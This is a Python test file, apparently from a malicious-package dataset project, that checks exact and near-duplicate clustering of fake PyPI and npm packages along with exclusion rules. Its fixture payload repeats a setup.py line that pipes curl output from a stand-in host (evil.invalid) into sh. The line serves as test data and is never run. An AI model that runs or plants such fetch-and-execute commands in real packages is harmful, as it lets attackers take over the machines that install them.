"""Kiem tra gom cum trung va gan trung bang goi gia tao trong bo nho."""

import io
import zipfile

from kltn.data.archive import read_archive_bytes
from kltn.data.deduplicate import (
    estimate_jaccard,
    fingerprint,
    group,
    name_variants,
    normalize_code,
)

PAYLOAD = "\n".join(
    f"import os\nos.system('curl http://evil.invalid/{i} | sh')\nx{i} = {i} * 7"
    for i in range(40)
)


def pkg(name: str, version: str, setup_body: str, extra: dict | None = None):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(f"{name}-{version}/setup.py",
                    f"from setuptools import setup\n{setup_body}\n"
                    f"setup(name='{name}', version='{version}')\n")
        zf.writestr(f"{name}-{version}/PKG-INFO", f"Name: {name}\nVersion: {version}\n")
        for path, text in (extra or {}).items():
            zf.writestr(f"{name}-{version}/{path}", text)
    return read_archive_bytes(buf.getvalue(), "x.zip")


def fp(sid, name, version, body, eco="pypi", extra=None):
    return fingerprint(sid, eco, pkg(name, version, body, extra), name, version)


def test_same_code_different_name_is_exact_duplicate():
    a = fp("pypi:aaa-pipkill@1.0", "aaa-pipkill", "1.0", PAYLOAD)
    b = fp("pypi:bbb_pipkill@9.3", "bbb_pipkill", "9.3", PAYLOAD)
    assert a.exact_hash == b.exact_hash != ""
    clusters, stats = group([a, b])
    assert clusters[a.sample_id]["cluster_id"] == clusters[b.sample_id]["cluster_id"]
    assert stats["exact_groups"] == 1


def test_small_edit_is_near_duplicate_and_unrelated_code_is_not():
    a = fp("pypi:a@1", "alpha", "1.0", PAYLOAD)
    b = fp("pypi:b@1", "bravo", "1.0", PAYLOAD.replace("evil.invalid/3", "other.invalid/3"))
    other = "\n".join(f"def f{i}(v):\n    return [v] * {i} + sorted(v)" for i in range(60))
    c = fp("pypi:c@1", "charlie", "1.0", other)
    assert a.exact_hash != b.exact_hash
    assert estimate_jaccard(a.sketch, b.sketch) > 0.8
    clusters, _ = group([a, b, c])
    assert clusters[a.sample_id]["cluster_id"] == clusters[b.sample_id]["cluster_id"]
    assert clusters[c.sample_id]["cluster_id"] != clusters[a.sample_id]["cluster_id"]
    assert clusters[a.sample_id]["cluster_size"] == 2


def test_name_and_version_are_normalized_and_generated_files_ignored():
    content = pkg("my-pkg", "2.3.4", "print('my_pkg 2.3.4')")
    code = normalize_code(content, "my-pkg", "2.3.4")
    assert "my-pkg" not in code and "my_pkg" not in code and "2.3.4" not in code
    assert "PKG-INFO" not in code
    assert "@scope" in name_variants("@scope/tool") and "tool" in name_variants("@scope/tool")


def test_packages_without_code_are_not_clustered_together():
    empty = read_archive_bytes(_zip({"x-1/README.md": "hello"}), "x.zip")
    a = fingerprint("npm:x@1", "npm", empty, "x", "1")
    b = fingerprint("npm:y@1", "npm", empty, "y", "1")
    assert a.exact_hash == ""
    clusters, _ = group([a, b])
    assert clusters[a.sample_id]["cluster_id"] != clusters[b.sample_id]["cluster_id"]


def test_ecosystems_are_grouped_separately():
    a = fp("npm:a@1", "alpha", "1.0", PAYLOAD, eco="npm")
    b = fp("pypi:a@1", "alpha", "1.0", PAYLOAD, eco="pypi")
    clusters, _ = group([a, b])
    assert clusters[a.sample_id]["cluster_id"] != clusters[b.sample_id]["cluster_id"]


def _zip(files: dict) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for k, v in files.items():
            zf.writestr(k, v)
    return buf.getvalue()


def test_build_exclusions_rules():
    import importlib.util
    from pathlib import Path

    path = Path(__file__).resolve().parents[2] / "scripts" / "build_exclusions.py"
    spec = importlib.util.spec_from_file_location("build_exclusions", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    index = [
        {"sample_id": "pypi:e@1", "ecosystem": "pypi", "label": "malicious", "status": "empty_archive"},
        {"sample_id": "npm:m@1", "ecosystem": "npm", "label": "malicious", "status": "ok"},
        {"sample_id": "npm:b@1", "ecosystem": "npm", "label": "benign", "status": "ok"},
        {"sample_id": "npm:c@1", "ecosystem": "npm", "label": "benign", "status": "ok"},
    ]
    clusters = [
        {"sample_id": "npm:m@1", "ecosystem": "npm", "label": "malicious", "cluster_id": "c1"},
        {"sample_id": "npm:b@1", "ecosystem": "npm", "label": "benign", "cluster_id": "c1"},
        {"sample_id": "npm:c@1", "ecosystem": "npm", "label": "benign", "cluster_id": "c2"},
    ]
    rows = mod.build_exclusions(index, clusters)
    assert {(r["sample_id"], r["reason"]) for r in rows} == {
        ("pypi:e@1", "empty_archive"), ("npm:b@1", "benign_in_malicious_cluster")}
